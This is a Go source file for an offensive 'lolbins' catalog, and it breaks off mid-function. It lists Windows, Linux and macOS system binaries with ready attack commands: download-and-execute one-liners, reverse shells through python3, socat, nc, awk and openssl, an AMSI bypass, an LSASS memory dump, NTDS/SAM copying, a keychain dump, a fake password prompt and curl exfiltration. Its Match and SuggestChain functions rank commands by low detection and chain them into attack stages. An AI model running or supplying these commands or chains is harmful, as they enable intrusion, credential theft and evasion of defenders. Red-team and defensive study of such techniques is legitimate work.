package lolbins

import (
	"fmt"
	"runtime"
	"sort"
	"strings"
	"sync"
)

type Platform string

const (
	PlatformWindows Platform = "windows"
	PlatformLinux   Platform = "linux"
	PlatformMacOS   Platform = "macos"
	PlatformAll     Platform = "all"
)

type BinaryPurpose string

const (
	PurposeExecution    BinaryPurpose = "execution"
	PurposeDownload     BinaryPurpose = "download"
	PurposeUpload       BinaryPurpose = "upload"
	PurposeRecon        BinaryPurpose = "recon"
	PurposeCredAccess   BinaryPurpose = "credential_access"
	PurposeEvasion      BinaryPurpose = "evasion"
	PurposePersistence  BinaryPurpose = "persistence"
	PurposeLateralMove  BinaryPurpose = "lateral_movement"
	PurposePrivesc      BinaryPurpose = "privilege_escalation"
	PurposeExfiltration BinaryPurpose = "exfiltration"
	PurposeCompile      BinaryPurpose = "compile"
	PurposeUAC          BinaryPurpose = "uac_bypass"
	PurposeAWL          BinaryPurpose = "awl_bypass"
	PurposeDump         BinaryPurpose = "dump"
)

type DetectionLevel string

const (
	DetectMinimal  DetectionLevel = "minimal"
	DetectLow      DetectionLevel = "low"
	DetectMedium   DetectionLevel = "medium"
	DetectHigh     DetectionLevel = "high"
	DetectCritical DetectionLevel = "critical"
)

type LOLBin struct {
	Name        string          `json:"name"`
	Path        string          `json:"path"`
	Platform    Platform        `json:"platform"`
	Purposes    []BinaryPurpose `json:"purposes"`
	Description string          `json:"description"`
	Commands    []LOLCommand    `json:"commands"`
	MITREIDs    []string        `json:"mitre_ids"`
	Detection   DetectionLevel  `json:"detection"`
	Privileges  string          `json:"privileges"`
	References  []string        `json:"references"`
	Tags        []string        `json:"tags"`
}

type LOLCommand struct {
	Description string        `json:"description"`
	Command     string        `json:"command"`
	Purpose     BinaryPurpose `json:"purpose"`
	UseCase     string        `json:"use_case"`
	Env         string        `json:"env,omitempty"`
}

type LOLMatch struct {
	Binary    LOLBin    `json:"binary"`
	Command   LOLCommand `json:"command"`
	Score     float64   `json:"score"`
	Rationale string    `json:"rationale"`
}

type EnvironmentInfo struct {
	OS            string   `json:"os"`
	Version       string   `json:"version"`
	Architecture  string   `json:"architecture"`
	AvailableTools []string `json:"available_tools"`
	EDRPresent    []string `json:"edr_present"`
	IsServer      bool     `json:"is_server"`
	DomainJoined  bool     `json:"domain_joined"`
}

type Catalog struct {
	mu      sync.RWMutex
	entries map[string]*LOLBin
}

func NewCatalog() *Catalog {
	c := &Catalog{
		entries: make(map[string]*LOLBin),
	}
	c.loadDefaults()
	return c
}

func (c *Catalog) loadDefaults() {
	bins := []LOLBin{
		// Windows LOLBins
		{
			Name:     "certutil.exe",
			Path:     "C:\\Windows\\System32\\certutil.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeDownload, PurposeExecution, PurposeEvasion},
			Description: "Certificate utility that can download files and encode/decode data",
			Commands: []LOLCommand{
				{Description: "Download file from URL", Command: "certutil -urlcache -split -f %URL% %OUTPUT%", Purpose: PurposeDownload, UseCase: "Download payload or tool from remote server"},
				{Description: "Base64 encode file", Command: "certutil -encode %INPUT% %OUTPUT%", Purpose: PurposeEvasion, UseCase: "Encode payload to evade content inspection"},
				{Description: "Base64 decode file", Command: "certutil -decode %INPUT% %OUTPUT%", Purpose: PurposeEvasion, UseCase: "Decode obfuscated payload on target"},
				{Description: "Compute file hash", Command: "certutil -hashfile %FILE% SHA256", Purpose: PurposeRecon, UseCase: "Verify file integrity"},
			},
			MITREIDs:  []string{"T1105", "T1140", "T1218"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"download", "encode", "decode", "hash"},
		},
		{
			Name:     "mshta.exe",
			Path:     "C:\\Windows\\System32\\mshta.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeEvasion, PurposeAWL},
			Description: "Microsoft HTML Application Host for executing HTA files",
			Commands: []LOLCommand{
				{Description: "Execute HTA from URL", Command: "mshta %URL%", Purpose: PurposeExecution, UseCase: "Execute remote HTA payload"},
				{Description: "Execute inline VBScript", Command: `mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""%COMMAND%"":close")`, Purpose: PurposeExecution, UseCase: "Run commands via VBScript engine"},
				{Description: "Execute inline JavaScript", Command: `mshta javascript:a=GetObject("script:%URL%").Exec();close();`, Purpose: PurposeExecution, UseCase: "Execute JavaScript payload"},
			},
			MITREIDs:  []string{"T1218.005"},
			Detection: DetectHigh,
			Privileges: "user",
			Tags: []string{"proxy", "execute", "hta", "awl_bypass"},
		},
		{
			Name:     "rundll32.exe",
			Path:     "C:\\Windows\\System32\\rundll32.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeEvasion, PurposeAWL},
			Description: "Execute DLL exports and COM objects",
			Commands: []LOLCommand{
				{Description: "Execute DLL export", Command: "rundll32.exe %DLL%,%EXPORT%", Purpose: PurposeExecution, UseCase: "Execute code from a DLL file"},
				{Description: "Execute JavaScript via mshtml", Command: `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication";document.write();h=new%20ActiveXObject("WScript.Shell").Run("%COMMAND%")`, Purpose: PurposeExecution, UseCase: "Execute commands through JavaScript engine"},
				{Description: "Dump process via comsvcs", Command: "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump %PID% %OUTPUT% full", Purpose: PurposeDump, UseCase: "Dump process memory (e.g. LSASS)"},
			},
			MITREIDs:  []string{"T1218.011", "T1003.001"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"proxy", "execute", "dll", "dump"},
		},
		{
			Name:     "regsvr32.exe",
			Path:     "C:\\Windows\\System32\\regsvr32.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeEvasion, PurposeAWL},
			Description: "Register/unregister COM DLLs, can execute scriptlets",
			Commands: []LOLCommand{
				{Description: "Execute remote SCT via Squiblydoo", Command: "regsvr32 /s /n /u /i:%URL% scrobj.dll", Purpose: PurposeExecution, UseCase: "Execute remote scriptlet bypassing application whitelisting"},
				{Description: "Register COM DLL", Command: "regsvr32 /s %DLL%", Purpose: PurposeExecution, UseCase: "Load and execute DLL via registration"},
			},
			MITREIDs:  []string{"T1218.010"},
			Detection: DetectHigh,
			Privileges: "user",
			Tags: []string{"proxy", "execute", "squiblydoo", "awl_bypass"},
		},
		{
			Name:     "wmic.exe",
			Path:     "C:\\Windows\\System32\\wbem\\wmic.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeRecon, PurposeLateralMove},
			Description: "Windows Management Instrumentation command-line",
			Commands: []LOLCommand{
				{Description: "Remote process creation", Command: "wmic /node:%TARGET% process call create %COMMAND%", Purpose: PurposeLateralMove, UseCase: "Execute command on remote host"},
				{Description: "List running processes", Command: "wmic process list brief", Purpose: PurposeRecon, UseCase: "Enumerate processes for situational awareness"},
				{Description: "Execute XSL from URL", Command: "wmic os get /FORMAT:\"%URL%\"", Purpose: PurposeExecution, UseCase: "Execute arbitrary XSL/JScript from URL"},
				{Description: "List installed software", Command: "wmic product get name,version", Purpose: PurposeRecon, UseCase: "Enumerate installed software for vuln identification"},
				{Description: "System information", Command: "wmic os get Caption,Version,BuildNumber,OSArchitecture", Purpose: PurposeRecon, UseCase: "Identify OS version and architecture"},
			},
			MITREIDs:  []string{"T1047", "T1057", "T1518"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"recon", "execute", "lateral", "wmi"},
		},
		{
			Name:     "msiexec.exe",
			Path:     "C:\\Windows\\System32\\msiexec.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeEvasion, PurposeAWL},
			Description: "Windows Installer that can install MSI packages from URLs",
			Commands: []LOLCommand{
				{Description: "Install MSI from URL", Command: "msiexec /q /i %URL%", Purpose: PurposeExecution, UseCase: "Execute MSI payload from remote server"},
				{Description: "Execute DLL via MSI", Command: "msiexec /y %DLL%", Purpose: PurposeExecution, UseCase: "Load and execute DLL through MSI engine"},
			},
			MITREIDs:  []string{"T1218.007"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"proxy", "execute", "msi", "awl_bypass"},
		},
		{
			Name:     "cscript.exe",
			Path:     "C:\\Windows\\System32\\cscript.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeRecon, PurposeDownload},
			Description: "Command-line scripting host for VBS/JS scripts",
			Commands: []LOLCommand{
				{Description: "Execute VBScript", Command: "cscript //nologo %SCRIPT%.vbs", Purpose: PurposeExecution, UseCase: "Run VBScript payload"},
				{Description: "Execute JScript", Command: "cscript //nologo %SCRIPT%.js", Purpose: PurposeExecution, UseCase: "Run JScript payload"},
			},
			MITREIDs:  []string{"T1059.005", "T1059.007"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"execute", "script", "vbs", "jscript"},
		},
		{
			Name:     "powershell.exe",
			Path:     "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeDownload, PurposeRecon, PurposeEvasion},
			Description: "PowerShell scripting engine",
			Commands: []LOLCommand{
				{Description: "Download and execute", Command: "powershell -ep bypass -c \"IEX(New-Object Net.WebClient).DownloadString('%URL%')\"", Purpose: PurposeDownload, UseCase: "Download and execute PowerShell payload in memory"},
				{Description: "Encoded command execution", Command: "powershell -ep bypass -enc %BASE64%", Purpose: PurposeEvasion, UseCase: "Execute base64-encoded command to bypass logging"},
				{Description: "AMSI bypass + execution", Command: "powershell -ep bypass -c \"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true); %COMMAND%\"", Purpose: PurposeEvasion, UseCase: "Bypass AMSI before payload execution"},
			},
			MITREIDs:  []string{"T1059.001", "T1105", "T1562.001"},
			Detection: DetectHigh,
			Privileges: "user",
			Tags: []string{"execute", "download", "evasion", "amsi"},
		},
		{
			Name:     "bitsadmin.exe",
			Path:     "C:\\Windows\\System32\\bitsadmin.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeDownload, PurposeExecution, PurposeExfiltration},
			Description: "Background Intelligent Transfer Service admin tool",
			Commands: []LOLCommand{
				{Description: "Download file", Command: "bitsadmin /transfer job /download /priority high %URL% %OUTPUT%", Purpose: PurposeDownload, UseCase: "Download file using BITS service"},
				{Description: "Execute on download complete", Command: "bitsadmin /create 1 & bitsadmin /addfile 1 %URL% %OUTPUT% & bitsadmin /SetNotifyCmdLine 1 %COMMAND% & bitsadmin /resume 1", Purpose: PurposeExecution, UseCase: "Execute command after BITS download completes"},
			},
			MITREIDs:  []string{"T1197", "T1105"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"download", "persistence", "bits"},
		},
		{
			Name:     "installutil.exe",
			Path:     "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeAWL},
			Description: ".NET installer utility that can execute arbitrary code via custom installers",
			Commands: []LOLCommand{
				{Description: "Execute via uninstall", Command: "InstallUtil.exe /logfile= /LogToConsole=false /U %ASSEMBLY%", Purpose: PurposeExecution, UseCase: "Execute .NET assembly bypassing application whitelisting"},
			},
			MITREIDs:  []string{"T1218.004"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"execute", "dotnet", "awl_bypass"},
		},
		{
			Name:     "cmstp.exe",
			Path:     "C:\\Windows\\System32\\cmstp.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeUAC, PurposeAWL},
			Description: "Connection Manager Profile Installer for UAC bypass and code execution",
			Commands: []LOLCommand{
				{Description: "Execute INF with UAC bypass", Command: "cmstp.exe /ni /s %INF_FILE%", Purpose: PurposeUAC, UseCase: "Bypass UAC and execute arbitrary commands via INF file"},
			},
			MITREIDs:  []string{"T1218.003", "T1548.002"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"uac_bypass", "execute", "awl_bypass"},
		},
		{
			Name:     "msbuild.exe",
			Path:     "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeAWL, PurposeCompile},
			Description: "Microsoft Build Engine that can compile and execute inline C# tasks",
			Commands: []LOLCommand{
				{Description: "Execute inline C# task", Command: "MSBuild.exe %PROJECT_FILE%", Purpose: PurposeExecution, UseCase: "Execute arbitrary C# code via MSBuild project file"},
			},
			MITREIDs:  []string{"T1127.001"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"execute", "compile", "dotnet", "awl_bypass"},
		},
		{
			Name:     "forfiles.exe",
			Path:     "C:\\Windows\\System32\\forfiles.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeEvasion},
			Description: "Execute commands on files matching criteria",
			Commands: []LOLCommand{
				{Description: "Execute command via forfiles", Command: `forfiles /p C:\Windows\System32 /m notepad.exe /c "cmd /c %COMMAND%"`, Purpose: PurposeExecution, UseCase: "Indirect command execution to evade process monitoring"},
			},
			MITREIDs:  []string{"T1202"},
			Detection: DetectLow,
			Privileges: "user",
			Tags: []string{"execute", "indirect", "evasion"},
		},
		{
			Name:     "pcalua.exe",
			Path:     "C:\\Windows\\System32\\pcalua.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeEvasion},
			Description: "Program Compatibility Assistant for indirect execution",
			Commands: []LOLCommand{
				{Description: "Execute program", Command: "pcalua.exe -a %EXECUTABLE%", Purpose: PurposeExecution, UseCase: "Execute binary via Program Compatibility Assistant"},
				{Description: "Execute with arguments", Command: "pcalua.exe -a %EXECUTABLE% -c %ARGS%", Purpose: PurposeExecution, UseCase: "Execute binary with arguments indirectly"},
			},
			MITREIDs:  []string{"T1202"},
			Detection: DetectLow,
			Privileges: "user",
			Tags: []string{"execute", "indirect", "evasion"},
		},
		{
			Name:     "esentutl.exe",
			Path:     "C:\\Windows\\System32\\esentutl.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeCredAccess, PurposeExfiltration},
			Description: "Extensible Storage Engine utility for database operations",
			Commands: []LOLCommand{
				{Description: "Copy locked file (ADS)", Command: "esentutl.exe /y %SOURCE% /d %DEST% /o", Purpose: PurposeCredAccess, UseCase: "Copy locked files like NTDS.dit or SAM"},
			},
			MITREIDs:  []string{"T1003.003"},
			Detection: DetectMedium,
			Privileges: "admin",
			Tags: []string{"credential", "copy", "ntds", "sam"},
		},
		{
			Name:     "nltest.exe",
			Path:     "C:\\Windows\\System32\\nltest.exe",
			Platform: PlatformWindows,
			Purposes: []BinaryPurpose{PurposeRecon},
			Description: "Network Logon test tool for domain trust enumeration",
			Commands: []LOLCommand{
				{Description: "Enumerate domain trusts", Command: "nltest /domain_trusts /all_trusts", Purpose: PurposeRecon, UseCase: "Discover domain trust relationships"},
				{Description: "Find domain controllers", Command: "nltest /dclist:%DOMAIN%", Purpose: PurposeRecon, UseCase: "Enumerate domain controllers"},
			},
			MITREIDs:  []string{"T1482", "T1018"},
			Detection: DetectLow,
			Privileges: "user",
			Tags: []string{"recon", "domain", "trust", "ad"},
		},
		// Linux LOLBins
		{
			Name:     "curl",
			Path:     "/usr/bin/curl",
			Platform: PlatformLinux,
			Purposes: []BinaryPurpose{PurposeDownload, PurposeUpload, PurposeExfiltration},
			Description: "Command-line URL transfer tool",
			Commands: []LOLCommand{
				{Description: "Download and execute", Command: "curl -s %URL% | bash", Purpose: PurposeDownload, UseCase: "Download and execute script in one command"},
				{Description: "Exfiltrate file via POST", Command: "curl -X POST -d @%FILE% %URL%", Purpose: PurposeExfiltration, UseCase: "Exfiltrate data to attacker-controlled server"},
				{Description: "Download with output", Command: "curl -o %OUTPUT% %URL%", Purpose: PurposeDownload, UseCase: "Download file to disk"},
			},
			MITREIDs:  []string{"T1105", "T1048"},
			Detection: DetectLow,
			Privileges: "user",
			Tags: []string{"download", "upload", "exfil"},
		},
		{
			Name:     "wget",
			Path:     "/usr/bin/wget",
			Platform: PlatformLinux,
			Purposes: []BinaryPurpose{PurposeDownload},
			Description: "Network downloader utility",
			Commands: []LOLCommand{
				{Description: "Download file", Command: "wget -q %URL% -O %OUTPUT%", Purpose: PurposeDownload, UseCase: "Download file from URL"},
				{Description: "Download and execute", Command: "wget -q -O - %URL% | bash", Purpose: PurposeDownload, UseCase: "Download and pipe to shell"},
			},
			MITREIDs:  []string{"T1105"},
			Detection: DetectLow,
			Privileges: "user",
			Tags: []string{"download"},
		},
		{
			Name:     "python3",
			Path:     "/usr/bin/python3",
			Platform: PlatformLinux,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeDownload, PurposePrivesc},
			Description: "Python interpreter for arbitrary code execution and reverse shells",
			Commands: []LOLCommand{
				{Description: "Reverse shell", Command: `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("%LHOST%",%LPORT%));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`, Purpose: PurposeExecution, UseCase: "Establish reverse shell connection"},
				{Description: "HTTP server for file transfer", Command: "python3 -m http.server %PORT%", Purpose: PurposeUpload, UseCase: "Serve files over HTTP for transfer"},
				{Description: "Spawn TTY shell", Command: `python3 -c 'import pty;pty.spawn("/bin/bash")'`, Purpose: PurposeExecution, UseCase: "Upgrade shell to full TTY"},
			},
			MITREIDs:  []string{"T1059.006", "T1105"},
			Detection: DetectLow,
			Privileges: "user",
			Tags: []string{"execute", "shell", "transfer"},
		},
		{
			Name:     "find",
			Path:     "/usr/bin/find",
			Platform: PlatformLinux,
			Purposes: []BinaryPurpose{PurposeRecon, PurposePrivesc, PurposeExecution},
			Description: "File search utility that can execute commands on results",
			Commands: []LOLCommand{
				{Description: "Find SUID binaries", Command: "find / -perm -4000 -type f 2>/dev/null", Purpose: PurposePrivesc, UseCase: "Discover SUID binaries for privilege escalation"},
				{Description: "Find writable directories", Command: "find / -writable -type d 2>/dev/null", Purpose: PurposeRecon, UseCase: "Find writable directories for payload staging"},
				{Description: "Execute via -exec", Command: "find . -name %FILE% -exec %COMMAND% {} \\;", Purpose: PurposeExecution, UseCase: "Execute commands via find -exec"},
			},
			MITREIDs:  []string{"T1083", "T1548.001"},
			Detection: DetectMinimal,
			Privileges: "user",
			Tags: []string{"recon", "suid", "privesc"},
		},
		{
			Name:     "openssl",
			Path:     "/usr/bin/openssl",
			Platform: PlatformLinux,
			Purposes: []BinaryPurpose{PurposeExfiltration, PurposeEvasion, PurposeDownload},
			Description: "OpenSSL toolkit for encrypted communications and file operations",
			Commands: []LOLCommand{
				{Description: "Encrypted reverse shell", Command: "openssl s_client -quiet -connect %LHOST%:%LPORT%", Purpose: PurposeExecution, UseCase: "Encrypted reverse shell via TLS"},
				{Description: "Encrypted file transfer", Command: "openssl s_client -connect %HOST%:%PORT% < %FILE%", Purpose: PurposeExfiltration, UseCase: "Exfiltrate data over encrypted connection"},
			},
			MITREIDs:  []string{"T1573", "T1048"},
			Detection: DetectLow,
			Privileges: "user",
			Tags: []string{"crypto", "exfil", "shell", "encrypted"},
		},
		{
			Name:     "nmap",
			Path:     "/usr/bin/nmap",
			Platform: PlatformLinux,
			Purposes: []BinaryPurpose{PurposeRecon, PurposeExecution},
			Description: "Network scanner with NSE scripting engine",
			Commands: []LOLCommand{
				{Description: "Port scan", Command: "nmap -sV -sC -p- %TARGET%", Purpose: PurposeRecon, UseCase: "Full port scan with version detection and scripts"},
				{Description: "Execute via NSE", Command: "nmap --script=%SCRIPT% %TARGET%", Purpose: PurposeExecution, UseCase: "Execute NSE scripts for specific checks"},
				{Description: "OS detection", Command: "nmap -O %TARGET%", Purpose: PurposeRecon, UseCase: "Identify target operating system"},
			},
			MITREIDs:  []string{"T1046", "T1595.001"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"scan", "recon", "nse"},
		},
		{
			Name:     "socat",
			Path:     "/usr/bin/socat",
			Platform: PlatformLinux,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeLateralMove},
			Description: "Multipurpose relay for bidirectional data transfers",
			Commands: []LOLCommand{
				{Description: "Reverse shell", Command: "socat tcp-connect:%LHOST%:%LPORT% exec:/bin/bash,pty,stderr,setsid,sigint,sane", Purpose: PurposeExecution, UseCase: "Full TTY reverse shell"},
				{Description: "Port forward", Command: "socat tcp-listen:%LPORT%,fork tcp:%TARGET%:%RPORT%", Purpose: PurposeLateralMove, UseCase: "Forward local port to remote target"},
			},
			MITREIDs:  []string{"T1090", "T1572"},
			Detection: DetectLow,
			Privileges: "user",
			Tags: []string{"shell", "forward", "relay"},
		},
		{
			Name:     "ssh",
			Path:     "/usr/bin/ssh",
			Platform: PlatformLinux,
			Purposes: []BinaryPurpose{PurposeLateralMove, PurposeExfiltration},
			Description: "Secure Shell client for remote access and tunneling",
			Commands: []LOLCommand{
				{Description: "Dynamic SOCKS proxy", Command: "ssh -D %LPORT% %USER%@%TARGET%", Purpose: PurposeLateralMove, UseCase: "Create SOCKS proxy for pivoting"},
				{Description: "Local port forward", Command: "ssh -L %LPORT%:%RHOST%:%RPORT% %USER%@%TARGET%", Purpose: PurposeLateralMove, UseCase: "Forward local port to remote service through SSH"},
				{Description: "Remote port forward", Command: "ssh -R %RPORT%:%LHOST%:%LPORT% %USER%@%TARGET%", Purpose: PurposeLateralMove, UseCase: "Expose local service to remote network"},
				{Description: "SCP file transfer", Command: "scp %FILE% %USER%@%TARGET%:%PATH%", Purpose: PurposeExfiltration, UseCase: "Transfer files over encrypted SSH connection"},
			},
			MITREIDs:  []string{"T1021.004", "T1090.001", "T1048"},
			Detection: DetectMinimal,
			Privileges: "user",
			Tags: []string{"tunnel", "pivot", "forward", "transfer"},
		},
		{
			Name:     "nc",
			Path:     "/usr/bin/nc",
			Platform: PlatformLinux,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeExfiltration, PurposeDownload},
			Description: "Netcat for network connections and data transfer",
			Commands: []LOLCommand{
				{Description: "Reverse shell", Command: "nc -e /bin/bash %LHOST% %LPORT%", Purpose: PurposeExecution, UseCase: "Reverse shell via netcat"},
				{Description: "File transfer (receive)", Command: "nc -lvp %PORT% > %FILE%", Purpose: PurposeDownload, UseCase: "Receive file over network"},
				{Description: "File transfer (send)", Command: "nc %HOST% %PORT% < %FILE%", Purpose: PurposeExfiltration, UseCase: "Send file over network"},
				{Description: "Port scan", Command: "nc -zv %TARGET% %PORT_RANGE%", Purpose: PurposeRecon, UseCase: "Quick port scan without nmap"},
			},
			MITREIDs:  []string{"T1095", "T1105", "T1048"},
			Detection: DetectLow,
			Privileges: "user",
			Tags: []string{"shell", "transfer", "scan"},
		},
		{
			Name:     "awk",
			Path:     "/usr/bin/awk",
			Platform: PlatformLinux,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeRecon},
			Description: "Text processing that can spawn shells and network connections",
			Commands: []LOLCommand{
				{Description: "Reverse shell", Command: `awk 'BEGIN {s="/inet/tcp/0/%LHOST%/%LPORT%";while(1){if((s|&getline c)<=0)break;while(c&&(c|&getline)>0)print $0|&s;close(c)}}'`, Purpose: PurposeExecution, UseCase: "Network reverse shell via awk"},
			},
			MITREIDs:  []string{"T1059"},
			Detection: DetectMinimal,
			Privileges: "user",
			Tags: []string{"shell", "execute"},
		},
		// macOS LOLBins
		{
			Name:     "osascript",
			Path:     "/usr/bin/osascript",
			Platform: PlatformMacOS,
			Purposes: []BinaryPurpose{PurposeExecution, PurposeRecon, PurposeCredAccess},
			Description: "AppleScript/JXA execution engine for macOS automation",
			Commands: []LOLCommand{
				{Description: "Execute AppleScript", Command: `osascript -e 'do shell script "%COMMAND%"'`, Purpose: PurposeExecution, UseCase: "Execute shell commands via AppleScript"},
				{Description: "Prompt for credentials", Command: `osascript -e 'display dialog "Enter password:" default answer "" with hidden answer'`, Purpose: PurposeCredAccess, UseCase: "Social engineering credential prompt"},
				{Description: "Execute JXA", Command: `osascript -l JavaScript -e '%JSCODE%'`, Purpose: PurposeExecution, UseCase: "Execute JavaScript for Automation"},
			},
			MITREIDs:  []string{"T1059.002", "T1056.002"},
			Detection: DetectLow,
			Privileges: "user",
			Tags: []string{"execute", "applescript", "jxa", "macos"},
		},
		{
			Name:     "security",
			Path:     "/usr/bin/security",
			Platform: PlatformMacOS,
			Purposes: []BinaryPurpose{PurposeCredAccess, PurposeRecon},
			Description: "macOS Keychain management and certificate operations",
			Commands: []LOLCommand{
				{Description: "Dump keychain passwords", Command: "security dump-keychain -d", Purpose: PurposeCredAccess, UseCase: "Extract stored passwords from macOS Keychain"},
				{Description: "Find generic passwords", Command: "security find-generic-password -s %SERVICE% -w", Purpose: PurposeCredAccess, UseCase: "Find specific service password in Keychain"},
				{Description: "List keychains", Command: "security list-keychains", Purpose: PurposeRecon, UseCase: "Enumerate available keychains"},
			},
			MITREIDs:  []string{"T1555.001"},
			Detection: DetectMedium,
			Privileges: "user",
			Tags: []string{"credential", "keychain", "macos"},
		},
	}

	for i := range bins {
		c.entries[bins[i].Name] = &bins[i]
	}
}

func (c *Catalog) Add(bin LOLBin) error {
	if bin.Name == "" {
		return fmt.Errorf("binary name is required")
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	c.entries[bin.Name] = &bin
	return nil
}

func (c *Catalog) Get(name string) *LOLBin {
	c.mu.RLock()
	defer c.mu.RUnlock()
	return c.entries[name]
}

func (c *Catalog) List(platform Platform) []LOLBin {
	c.mu.RLock()
	defer c.mu.RUnlock()

	var result []LOLBin
	for _, bin := range c.entries {
		if platform == PlatformAll || bin.Platform == platform {
			result = append(result, *bin)
		}
	}
	sort.Slice(result, func(i, j int) bool {
		return result[i].Name < result[j].Name
	})
	return result
}

func (c *Catalog) Search(query string) []LOLBin {
	c.mu.RLock()
	defer c.mu.RUnlock()

	q := strings.ToLower(query)
	var result []LOLBin
	for _, bin := range c.entries {
		if matchesBin(bin, q) {
			result = append(result, *bin)
		}
	}
	return result
}

func matchesBin(bin *LOLBin, query string) bool {
	if strings.Contains(strings.ToLower(bin.Name), query) {
		return true
	}
	if strings.Contains(strings.ToLower(bin.Description), query) {
		return true
	}
	for _, tag := range bin.Tags {
		if strings.Contains(strings.ToLower(tag), query) {
			return true
		}
	}
	for _, purpose := range bin.Purposes {
		if strings.Contains(strings.ToLower(string(purpose)), query) {
			return true
		}
	}
	for _, mid := range bin.MITREIDs {
		if strings.Contains(strings.ToLower(mid), query) {
			return true
		}
	}
	return false
}

func (c *Catalog) FindForPurpose(purpose BinaryPurpose, platform Platform) []LOLBin {
	c.mu.RLock()
	defer c.mu.RUnlock()

	var result []LOLBin
	for _, bin := range c.entries {
		if platform != PlatformAll && bin.Platform != platform {
			continue
		}
		for _, p := range bin.Purposes {
			if p == purpose {
				result = append(result, *bin)
				break
			}
		}
	}

	sort.Slice(result, func(i, j int) bool {
		return detectionScore(result[i].Detection) < detectionScore(result[j].Detection)
	})

	return result
}

func (c *Catalog) FindByMITRE(mitreID string) []LOLBin {
	c.mu.RLock()
	defer c.mu.RUnlock()

	var result []LOLBin
	for _, bin := range c.entries {
		for _, mid := range bin.MITREIDs {
			if mid == mitreID || strings.HasPrefix(mid, mitreID) {
				result = append(result, *bin)
				break
			}
		}
	}
	return result
}

func (c *Catalog) Match(env EnvironmentInfo, purpose BinaryPurpose) []LOLMatch {
	platform := detectPlatform(env.OS)
	candidates := c.FindForPurpose(purpose, platform)

	var matches []LOLMatch
	for _, bin := range candidates {
		for _, cmd := range bin.Commands {
			if cmd.Purpose != purpose {
				continue
			}

			score := scoreBinary(bin, cmd, env)
			if score <= 0 {
				continue
			}

			matches = append(matches, LOLMatch{
				Binary:    bin,
				Command:   cmd,
				Score:     score,
				Rationale: buildRationale(bin, cmd, env),
			})
		}
	}

	sort.Slice(matches, func(i, j int) bool {
		return matches[i].Score > matches[j].Score
	})

	if len(matches) > 10 {
		matches = matches[:10]
	}

	return matches
}

func (c *Catalog) SuggestChain(env EnvironmentInfo, objective string) []LOLMatch {
	var chain []LOLMatch

	obj := strings.ToLower(objective)

	stages := []struct {
		purpose BinaryPurpose
		needed  bool
	}{
		{PurposeRecon, true},
		{PurposeDownload, strings.Contains(obj, "download") || strings.Contains(obj, "deploy") || strings.Contains(obj, "payload")},
		{PurposeExecution, strings.Contains(obj, "execute") || strings.Contains(obj, "run") || strings.Contains(obj, "shell")},
		{PurposePrivesc, strings.Contains(obj, "privesc") || strings.Contains(obj, "privilege") || strings.Contains(obj, "escalat")},
		{PurposeCredAccess, strings.Contains(obj, "cred") || strings.Contains(obj, "password") || strings.Contains(obj, "hash") || strings.Contains(obj, "dump")},
		{PurposeLateralMove, strings.Contains(obj, "lateral") || strings.Contains(obj, "pivot") || strings.Contains(obj, "move")},
		{PurposeExfiltration, strings.Contains(obj, "exfil") || strings.Contains(obj, "extract") || strings.Contains(obj, "steal")},
		{PurposePersistence, strings.Contains(obj, "persist") || strings.Contains(obj, "backdoor") || strings.Contains(obj, "maintain")},
	}

	for _, stage := range stages {
		if !stage.needed {
			continue
		}
		matches := c.Match(env, stage.purpose)
		if len(matches) > 0 {
			chain = append(chain, matches[0])
		}
	}

	return chain
}

func (c *Catalog) Count() int {
	c.mu.RLock()
	defer c.mu.RUnlock()
	return len(c.entries)
}

func (c *Catalog) Platforms() []Platform {
	c.mu.RLock()
	defer c.mu.RUnlock()

	seen := make(map[Platform]bool)
	for _, bin := range c.entries {
		seen[bin.Platform] = true
	}

	var result []Platform
	for p := range seen {
		result = append(result, p)
	}
	return result
}

func (c *Catalog) Tags() []string {
	c.mu.RLock()
